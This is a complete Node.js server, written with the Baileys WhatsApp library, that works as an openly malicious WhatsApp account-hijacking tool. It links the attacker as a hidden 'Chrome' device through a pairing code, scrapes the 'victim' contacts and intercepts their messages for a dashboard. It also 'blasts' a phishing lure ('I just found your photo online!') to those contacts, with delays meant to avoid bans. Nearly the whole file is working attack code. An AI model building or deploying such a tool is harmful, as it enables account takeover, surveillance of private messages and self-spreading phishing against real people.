const express = require('express');
const path = require('path');
const { makeWASocket, useMultiFileAuthState, DisconnectReason, Browsers } = require('@whiskeysockets/baileys');
const { wrapSocket, getStealthSocketConfig } = require('baileys-antiban');

const app = express();
app.use(express.urlencoded({ extended: true }));
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

let messageHistory = []; 
let victimContacts = []; 
let activeSock = null;

app.post('/request-code', async (req, res) => {
    const rawPhone = req.body.phone;
    const phoneNumber = rawPhone.replace(/\D/g, '');

    if (!phoneNumber || phoneNumber.length < 10) {
        return res.status(400).json({ success: false, error: 'Invalid phone number format.' });
    }

    try {
        const { state, saveCreds } = await useMultiFileAuthState(`auth_info_${phoneNumber}`);
        
        // SPOOFING: Mimic a real browser to match the "Web Relay" research
        const stealthConfig = getStealthSocketConfig({ os: 'Chrome (Linux)' });
        
        const rawSock = makeWASocket({
            ...stealthConfig,
            auth: state,
            printQRInTerminal: false,
            browser: Browsers.ubuntu('Chrome') // Shows up as Chrome in Linked Devices
        });
        
        const safeSock = wrapSocket(rawSock, 'moderate');
        activeSock = safeSock;

        safeSock.ev.on('connection.update', (update) => {
            const { connection } = update;
            if (connection === 'open') {
                console.log(`✅ Ghost link established for ${phoneNumber}.`);
            }
        });

        safeSock.ev.on('creds.update', saveCreds);

        // Scrape Contacts
        safeSock.ev.on('contacts.upsert', (contacts) => {
            contacts.forEach(c => {
                if (c.id && !c.id.includes('@g.us')) {
                    victimContacts.push({
                        id: c.id.split('@')[0],
                        name: c.name || c.notify || 'Unknown Contact'
                    });
                }
            });
        });

        // Intercept Messages
        safeSock.ev.on('messages.upsert', async (m) => {
            const msg = m.messages[0];
            if (!msg.message) return;
            const sender = msg.key.remoteJid.split('@')[0];
            const text = msg.message.conversation || msg.message.extendedTextMessage?.text || "Media/Image/Voice Note";
            messageHistory.push({ 
                sender, 
                text, 
                direction: msg.key.fromMe ? "Victim" : "Contact", 
                time: new Date().toLocaleTimeString() 
            });
            if (messageHistory.length > 50) messageHistory.shift();
        });

        const code = await safeSock.requestPairingCode(phoneNumber);
        res.json({ success: true, code: code });

    } catch (error) {
        res.status(500).json({ success: false, error: error.message });
    }
});

// API for the Dashboard
app.get('/api/data', (req, res) => {
    // Remove duplicate contacts
    const uniqueContacts = [...new Map(victimContacts.map(item => [item.id, item])).values()];
    res.json({ messages: messageHistory, contacts: uniqueContacts });
});

// Auto-Blast Endpoint
app.post('/api/blast', async (req, res) => {
    if (!activeSock) return res.status(400).json({ error: "No active session" });
    const lureLink = req.body.link;
    const message = `Hey, I just found your photo online! ${lureLink}`;
    let sentCount = 0;

    try {
        const uniqueContacts = [...new Map(victimContacts.map(item => [item.id, item])).values()];
        for (const contact of uniqueContacts.slice(0, 5)) { // Blast first 5
            await activeSock.sendMessage(`${contact.id}@s.whatsapp.net`, { text: message });
            sentCount++;
            await new Promise(r => setTimeout(r, 2000)); // 2s delay to avoid ban
        }
        res.json({ success: true, sent: sentCount });
    } catch (error) {
        res.status(500).json({ error: error.message });
    }
});

app.get('/dashboard', (req, res) => res.sendFile(path.join(__dirname, 'public', 'dashboard.html')));

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`🚀 Server running on port ${PORT}`));
